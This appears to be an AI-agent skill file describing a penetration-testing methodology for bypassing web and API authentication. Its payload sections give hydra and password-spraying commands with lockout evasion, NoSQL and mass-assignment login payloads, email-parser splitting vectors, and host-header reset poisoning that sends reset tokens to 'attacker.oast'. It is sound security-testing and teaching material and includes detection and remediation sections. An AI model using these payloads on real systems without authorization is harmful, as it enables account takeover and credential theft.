---
name: godmode-auth-bypass
description: "Broad authentication bypass for authorized web/API testing: logic flaws (skipping steps, forced browsing to post-auth pages, response/status manipulation, mass-assignment of role/verified flags), default and weak credentials, credential stuffing and password spraying (rate-limit/lockout bypass), username enumeration, password-reset flaws (host-header poisoning, token leakage/predictability, reset-link reuse), registration flaws (email verification bypass, pre-account takeover), and multi-step/2FA step skipping. Covers mapping the auth state machine, intercepting each step in Burp, and safe PoC. Load when testing a login, signup, password-reset, or any gated endpoint for bypassable authentication."
version: "1.2.0"
last_verified: "2026-12-31"
category: auth
surface: "Web / API authentication flows"
severity: critical
difficulty: intermediate
triggers:
  - "authentication bypass"
  - "auth bypass"
  - "login bypass"
  - "default credentials"
  - "password spraying"
  - "credential stuffing"
  - "password reset poisoning"
  - "forced browsing"
  - "username enumeration"
  - "registration bypass"
tags:
  - authentication
  - bypass
  - access-control
  - auth
  - logic-flaw
mitre:
  - T1078
  - T1110
  - T1190
cwe:
  - CWE-287
  - CWE-306
  - CWE-640
  - CWE-620
owasp:
  - "A07:2021"
  - "A07:2025"
  - "A01:2021"
  - "A01:2025"
  - "WSTG-ATHN-04"
capec:
  - CAPEC-115
tools:
  - burp-suite
  - ffuf
  - hydra
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-session-attacks
  - godmode-mfa-bypass
  - godmode-jwt
  - godmode-oauth
  - godmode-api-abuse
  - godmode-account-takeover
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Authentication vulnerabilities"
    url: "https://portswigger.net/web-security/authentication"
    kind: docs
  - title: "PortSwigger — Password reset poisoning (Host header)"
    url: "https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning"
    kind: docs
  - title: "OWASP WSTG — Testing for Authentication"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/04-Authentication_Testing/"
    kind: standard
  - title: "HackerOne — How Inadequate Authentication Logic Led to MFA Bypass and ATO"
    url: "https://www.hackerone.com/blog/how-inadequate-authentication-logic-led-mfa-bypass-and-account-takeover"
    kind: writeup
  - title: "OWASP Authentication Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html"
    kind: standard
  - title: "HackTricks — Login/Authentication bypass"
    url: "https://book.hacktricks.xyz/pentesting-web/login-bypass"
    kind: research
  - title: "NVD — CVE-2025-61132 (braindump host-header password-reset poisoning)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-61132"
    date: "2025"
    kind: cve
  - title: "CVE-2026-30459 — FuelCMS 1.5.2 Forgot Password reset-token theft (CVE record; references Pentest-Tools PTT-2025-029)"
    url: "https://www.cve.org/CVERecord?id=CVE-2026-30459"
    date: "2026-04-16"
    kind: cve
  - title: "PortSwigger Research — Splitting the email atom: exploiting parsers to bypass access controls (Gareth Heyes)"
    url: "https://portswigger.net/research/splitting-the-email-atom"
    date: "2024-08-07"
    kind: research
  - title: "PortSwigger Web Security Academy — Bypassing rate limits via race conditions"
    url: "https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits"
    kind: docs
---

# Authentication Bypass — Offensive Testing Methodology

Authentication is a state machine: unauthenticated -> (credentials) -> maybe (2FA) -> authenticated. Most bypasses aren't crypto breaks; they're the application forgetting to enforce a transition — a step you can skip, a page reachable without the gate, a response flag you can flip, a reset token you can predict or redirect, or a role you can assign yourself at signup. Find the transition the app trusts but doesn't verify.

> **Authorization:** Only test login, signup, and reset flows for accounts and apps within a written, authorized scope. Use test accounts you control; throttle brute-force to agreed limits; never lock out or take over real users. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the auth state machine.** Enumerate every endpoint in login, signup, password reset, email/phone verification, and 2FA. Note the order and what each step returns.
2. **Credentials path:** default/weak creds, enumeration, spraying/stuffing (within rate limits).
3. **Logic path:** skip a step, force-browse to post-auth, replay/omit parameters, flip response booleans, mass-assign privileged fields.
4. **Recovery path:** password-reset token predictability/leakage, host-header poisoning, reset-link reuse, email-change takeover.
5. **Registration path:** verification bypass, pre-account takeover, role self-assignment.
6. **Prove access** with a safe authenticated read between two test accounts; report the missing check.

---

## Reconnaissance & Surface Mapping

```text
# Enumerate the full flow in Burp; typical endpoints:
/login  /api/login  /auth/token
/register  /signup  /api/users
/forgot-password  /reset-password?token=...
/verify-email?token=...   /verify-otp
/account  /dashboard  /admin         # post-auth pages to force-browse
```

For each step record: HTTP method, params, the exact success vs failure response (status, body, length, redirects, JSON booleans like `"authenticated":false`, `"mfa_required":true`, `"role":"user"`), and what sets the session (cookie, JWT, server-side state).

---

## Detection & Triage

```text
# TRIAGE 1 — forced browsing / access control at the door
#   Request a post-auth page/endpoint with no session, a half-authenticated session,
#   or by changing method (GET->POST) / adding trailing chars (/admin/, /admin;, /admin.json).
#   Returns data -> authentication/authorization not enforced on that path.

# TRIAGE 2 — response manipulation
#   Intercept the login/2FA response; flip "success":false->true, "mfa_required":true->false,
#   or rewrite a 302-to-login into a 200. Client-trusting apps let you in.

# TRIAGE 3 — step skipping
#   Complete step 1 (password), then directly request the step-3 (post-2FA) endpoint,
#   reusing the intermediate token/cookie. Skips the gate entirely.

# TRIAGE 4 — recovery weakness
#   Trigger a reset; inspect the token (length/entropy/format), the email link host,
#   and whether the link is reusable/expires.
```

Decision tree (fastest, lowest-noise first):

```text
post-auth page reachable w/o session (T1)   -> broken access control. STOP, confirm a gated read.
else client-trusted response/status (T2)     -> flip boolean/status; confirm a SUBSEQUENT gated read.
else intermediate token = "authenticated" (T3)-> skip the step; request the final resource directly.
else reset link uses Host/X-Forwarded-Host    -> poison it, capture token at collaborator (T4).
else reset token weak/unbound/reusable         -> predict / IDOR the identifier in the confirm step.
else register accepts role/verified fields     -> mass-assign privilege; or pre-ATO via unverified email.
else credentials in scope                       -> enumerate users -> SPRAY one password (rate-limit bypass).
else counter not atomic                         -> single-packet race the login/OTP/reset.
```

Triage 1/2/3 are the fastest wins (no brute force, low noise). If the app is logic-tight, move to recovery, registration, then credentials.

---

## Exploitation

### 1. Default & weak credentials

```bash
# Try documented defaults for the specific product/appliance first (admin:admin, admin:password,
# vendor defaults from the device manual). Then a short, high-signal list.
hydra -L users.txt -P top-passwords.txt target https-post-form \
  "/login:user=^USER^&pass=^PASS^:F=Invalid"      # tune the failure string
```

Keep lists short and within agreed rate limits — this is about coverage of likely defaults, not mass brute force.

### 2. Username enumeration

```text
# Differential signals that leak valid usernames:
#  - different error text ("no such user" vs "wrong password")
#  - different response length/time (password hashing only runs for valid users -> timing)
#  - signup "email already registered"
#  - reset "we sent an email" vs "user not found"
```

Use enumeration to build a valid-user list, then spray.

### 3. Password spraying & lockout/rate-limit bypass

```text
# Spray ONE password across many users to dodge per-account lockout:
#   round 1: Spring2026!   round 2: <Company>2026!  (wait out lockout windows)
```

First find out what the throttle is keyed on (source IP, exact username string, endpoint, session) and whether the counter is atomic. The canonical rate-limit bypass ladder (forwarding-header rotation, path/case mutation, batching, race window, shadow endpoints) is in `godmode-api-abuse` (its `bypasses.md`); this skill keeps only the auth-specific lockout notes in [`bypasses.md`](bypasses.md).

### 4. Authentication logic flaws

```text
# Step skipping / forced browsing
#   POST /login (valid password) -> instead of following to /2fa, GET /dashboard directly.
# Response/status manipulation
#   {"success":false} -> {"success":true};  302 /login -> edit to 200 with set-cookie honored client-side.
# Parameter manipulation / mass assignment at login or profile:
#   add &role=admin, &isAdmin=true, &email_verified=true, &account_type=premium
# Array/second-factor tricks:
#   password[]=x  (type juggling on loose-typed backends), or omit the password param entirely.
# Null/empty/boolean injection where backend compares loosely (e.g. NoSQL {"$ne":null}).
```

### 5. Password-reset flaws

```text
# Host-header poisoning: if the reset email builds the link from the Host/X-Forwarded-Host,
#   set Host: attacker.oast -> victim's reset link points at you -> token exfil on click.
POST /forgot-password          Host: attacker.oast
# or:  X-Forwarded-Host: attacker.oast   /  Host: target, X-Forwarded-Host: attacker.oast
#
# Token weaknesses: predictable (sequential/timestamp/short), not tied to the user,
#   reusable after use, no expiry, or leaked via Referer when the reset page loads 3rd-party JS.
# Reset-without-old-password + account identifier swap:
#   change the "email"/"user_id" param in the reset-confirm step to a victim's.
# Password-reset token + IDOR: use your token but change the account it applies to.
```

### 6. Registration & email-verification bypass

```text
# Email verification bypass: access gated features before verifying; or forge/guess the verify token;
#   or register victim@target before they do (pre-account takeover) so their later SSO merges in.
# Role self-assignment: &role=admin at signup; or register on an internal/admin signup route.
# Duplicate/normalization: victim@target.com vs victim+x@target.com vs VICTIM@target.com
#   collapsing to the same account.
```

#### 6a. Email-address parser differentials (domain-gated signup, SSO trust)

When an app grants access because an address "ends in `@target.com`" (domain-restricted signup, auto-join of an org, "verified domain" in an IdP), the check and the mail library may disagree about where the mail actually goes. Gareth Heyes ("Splitting the email atom", PortSwigger, 2024-08-07) showed RFC 2047 encoded-word, quoted local parts, comments, UUCP bang paths, source-route/percent routing and malformed Punycode all producing a different delivery domain than the one validated. Reported impact: domain verification bypass on GitHub, Zendesk and GitLab, and a Joomla Punycode-to-HTML chain to RCE (CVE-2024-21725).

```text
# Probe whether the parser decodes encoded-word (watch your Collaborator for the mail):
=?x?q?=41=42=43collab=40<oast-host>=3e=20?=@target.com
# Quoted / comment forms the validator may mis-split:
"@"@target.com        (foo)user@(bar)target.com
# Routing forms (depend on the MTA, e.g. Sendmail / Postfix in the research):
<oast-host>!collab\@target.com          collab%<oast-host>(@target.com
```

Use the Hackvertor encoded-word tags and the Turbo Intruder script from the research repo to try the known splitting vectors. Proof is a verification mail for a `@target.com` address arriving at your own OAST mailbox; stop there. Full ATO chains (email change, merge, reset) are in `godmode-account-takeover`.

### 7. Multi-step / 2FA step bypass (overlaps godmode-mfa-bypass)

Complete the first factor, then request the post-2FA resource directly, or reuse the "password verified" token as if 2FA passed. Deep OTP/push attacks live in `godmode-mfa-bypass`.

---

## Payload Arsenal

The curated set above covers the common path; the **full arsenal** — forced-browsing path/verb/header tricks, response/status flips, step-skipping, parameter/mass-assignment lists, default-cred patterns, enumeration signals, the complete host-header reset-poisoning set, token-weakness and identifier-swap payloads, registration/verification bypass, email-normalization collisions, and single-packet race recipes — is in [`arsenal.md`](arsenal.md).

```text
# forced browse:  GET /admin/  /admin.json  /%2e/admin   X-Original-URL: /admin   X-Forwarded-For: 127.0.0.1
# response flip:  {"success":false}->true  {"mfa_required":true}->false  401->200
# mass assign:    &role=admin  &email_verified=true  {"isAdmin":true}  user[role]=admin
# NoSQL login:    username[$ne]=x&password[$ne]=x   {"password":{"$gt":""}}
# reset poison:   POST /forgot-password  Host: attacker.oast   (or X-Forwarded-Host: attacker.oast)
# reset IDOR:     POST /reset-confirm token=<yours>&email=<victim>
# enum:           "no such user" vs "wrong password"; signup "already registered"; timing
```

## Bypass Playbook

Most of these are logic/config flaws; the "bypass" is the untrusted transition. High-signal moves (full ladder in [`bypasses.md`](bypasses.md)):

- **Rate limit:** see `godmode-api-abuse` for the full ladder; for login the usual wins are a limiter that trusts a forwarding header, one keyed on the exact username string (case/format variants), or a non-atomic counter (single-packet race).
- **Lockout:** spray (one password, many users) over brute; respect windows; use N-1 attempts per account.
- **Host-header reset:** `Host` vs `X-Forwarded-Host` vs `X-Host`/`X-Forwarded-Server`, dup headers (last-wins), absolute-URI request line; confirm the spoofed host lands in the email link.
- **Forced browsing:** case/encoding/trailing-char path variants, `X-Original-URL`/`X-Rewrite-URL`, verb tampering.
- **Credential filters:** these are logic sinks; NoSQL operator injection past form parsers, SQLi-WAF evasion via `godmode-sqli`.

---

## Current Techniques & Recent CVEs

Verify any CVE/version against the vendor advisory before reporting.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2025 | **CVE-2025-61132 (braindump)** — reset link built from the `Host` header via Flask `url_for(_external=True)` with no fixed `SERVER_NAME` | Flask apps with unset `SERVER_NAME` | NVD; canonical modern reset-poisoning root cause |
| 2026-04 | **CVE-2026-30459 (FuelCMS 1.5.2)** — Forgot Password lets an unauthenticated attacker obtain a victim's reset token via a crafted link in the reset e-mail (Host-header reset poisoning, Pentest-Tools PTT-2025-029) | FuelCMS 1.5.2 reset flow | CVE record (MITRE CNA, published 2026-04-16) |
| 2024-08 | **Email-atom splitting** (encoded-word, Punycode, UUCP/source routes) bypasses domain-gated signup and IdP domain verification | GitHub, Zendesk, GitLab (fixed 2024); Ruby `mail` gem decoders; Joomla CVE-2024-21725 | PortSwigger Research (Heyes) |
| 2023+ | **Single-packet race to bypass rate limits** — parallel attempts beat a check-then-act counter | login/OTP/reset throttles not atomic | PortSwigger (Kettle, BH USA 2023); pivots to `godmode-race-condition` |
| ongoing | **Response/boolean manipulation & step skipping** | SPAs/APIs that trust client-side auth state | HackerOne write-up: inadequate logic -> MFA bypass + ATO |
| ongoing | **Rate-limit bypass via forwarding headers / username casing** | login, OTP, reset throttles keyed on IP or exact string | enables spraying & OTP brute; ladder in `godmode-api-abuse` |
| ongoing | **Host-header password-reset poisoning** | reset emails built from Host/X-Forwarded-Host | PortSwigger |
| ongoing | **Mass assignment of role/verified flags** at register/profile | over-permissive binders (Rails/Spring/Express) | OWASP A01 |
| ongoing | **Pre-account takeover** via unverified email + later SSO merge | social-login + local account apps | pivots with godmode-oauth |

Product-specific auth-bypass CVEs (appliances, admin panels) appear constantly — check the vendor advisory and affected versions for the exact target rather than citing from memory.

---

## Proving Impact (Safe PoC)

- Demonstrate between **two accounts you control**: bypass auth into the second account and perform one read-only action proving access (load its profile). Screenshot request + response.
- For reset poisoning, capture the token at **your** collaborator host and show one successful reset of your own second account — don't reset a real user.
- Avoid locking out real users, mass brute force beyond agreed limits, or changing real users' passwords/emails.

## Detection / Defender View

- **In logs:** many failed logins across distinct usernames with one password (spraying); login success from an IP/device with no prior MFA/first-factor event (step skipping); reset requests with unusual `Host`/`X-Forwarded-Host`; access to post-auth URLs with no authenticated session; signup/profile requests carrying `role`/`isAdmin`/`verified` fields; reset tokens used more than once or from a different IP than requested.
- **Signatures/queries:** alert on `X-Forwarded-Host`/`Host` mismatches on reset endpoints; detect per-password fan-out across accounts; flag 2FA-protected accounts reaching post-2FA endpoints without an OTP event; monitor mass-assignment field names in request bodies.
- **Hunt:** accounts whose role changed without an admin action; reset emails sent to one user but token redeemed from another context; enumeration patterns in error responses.

## Remediation

- **Enforce every transition server-side.** Never trust client-sent auth state, booleans, or redirects; the server decides authenticated/not and role.
- **Access control on all post-auth paths** (deny by default), independent of UI navigation — covers forced browsing.
- **Rate-limit and lockout** keyed on account *and* a trustworthy client signal; apply to login, OTP, and reset; use number-matching/CAPTCHA/backoff; don't trust forwarding headers for identity.
- **Robust password reset:** high-entropy, single-use, short-lived, user-bound tokens; build links from a server-side configured base URL, never the `Host`/`X-Forwarded-Host`; require current factor to change email/password where appropriate; invalidate sessions on reset.
- **Safe registration:** enforce email verification before privileged access; never authorise on the email domain alone, disable RFC 2047 encoded-word decoding in the mail library (or reject `=[?].+[?]=`), and re-validate addresses that come from an SSO provider; bind social identities only via an authenticated linking step; allowlist bindable fields (no `role`/`verified` from the client).
- Uniform error messages and timing to kill enumeration; follow the OWASP Authentication Cheat Sheet.

## Engagement Cheatsheet

```text
# 1. map every step of login/signup/reset/verify/2fa; record success-vs-fail responses
# 2. force-browse post-auth endpoints (no/partial session; method & suffix tricks)
# 3. manipulate response/status booleans; skip steps reusing intermediate token
# 4. enumerate users -> spray one password (rotate XFF, vary case) within limits
# 5. reset: Host/X-Forwarded-Host poisoning; token entropy/reuse; identifier swap
# 6. register: verification bypass, pre-ATO, &role=admin mass assignment
# 7. prove with two test accounts, safe read, report the untrusted transition
```

## Pitfalls & OPSEC

- Tune the hydra/ffuf failure matcher to the app's exact "invalid" signal or you'll get all-false or all-true results.
- Brute force and spraying lock out real users and page SOCs — stay within agreed rate/lockout limits and prefer logic flaws.
- A "successful" client-side flip (200/`success:true`) isn't a finding until a *subsequent authenticated request* actually returns gated data — confirm real access.
- Reset-poisoning requires the app to actually use the spoofed host in the email — verify the link, don't assume.
- Email normalization quirks differ per provider/app; test the specific target's behavior.

## Key References

- CWE-287, CWE-306 (missing authentication), CWE-640 (weak recovery), CWE-620 (unverified change); OWASP A07:2021/A07:2025, A01:2021/A01:2025, WSTG-ATHN-04; CAPEC-115; ATT&CK T1078, T1110, T1190.
- PortSwigger — Authentication vulnerabilities — https://portswigger.net/web-security/authentication
- PortSwigger — Password reset poisoning — https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning
- OWASP WSTG — Authentication Testing — https://owasp.org/www-project-web-security-testing-guide/
- OWASP Authentication Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- HackerOne — inadequate auth logic -> MFA bypass + ATO — https://www.hackerone.com/blog/how-inadequate-authentication-logic-led-mfa-bypass-and-account-takeover
- NVD — CVE-2025-61132 (host-header reset poisoning) — https://nvd.nist.gov/vuln/detail/CVE-2025-61132
- PortSwigger — Bypassing rate limits via race conditions — https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits
- CVE-2026-30459 (FuelCMS reset-token theft) — https://www.cve.org/CVERecord?id=CVE-2026-30459
- PortSwigger Research — Splitting the email atom (Heyes, 2024-08-07) — https://portswigger.net/research/splitting-the-email-atom
- Rate-limit bypass ladder (canonical): `godmode-api-abuse`; ATO chains: `godmode-account-takeover`
- HackTricks — Login bypass — https://book.hacktricks.xyz/pentesting-web/login-bypass
- Companion files: [`arsenal.md`](arsenal.md) (full attack set), [`bypasses.md`](bypasses.md) (lockout, reset-poisoning, forced-browsing and filter bypasses).
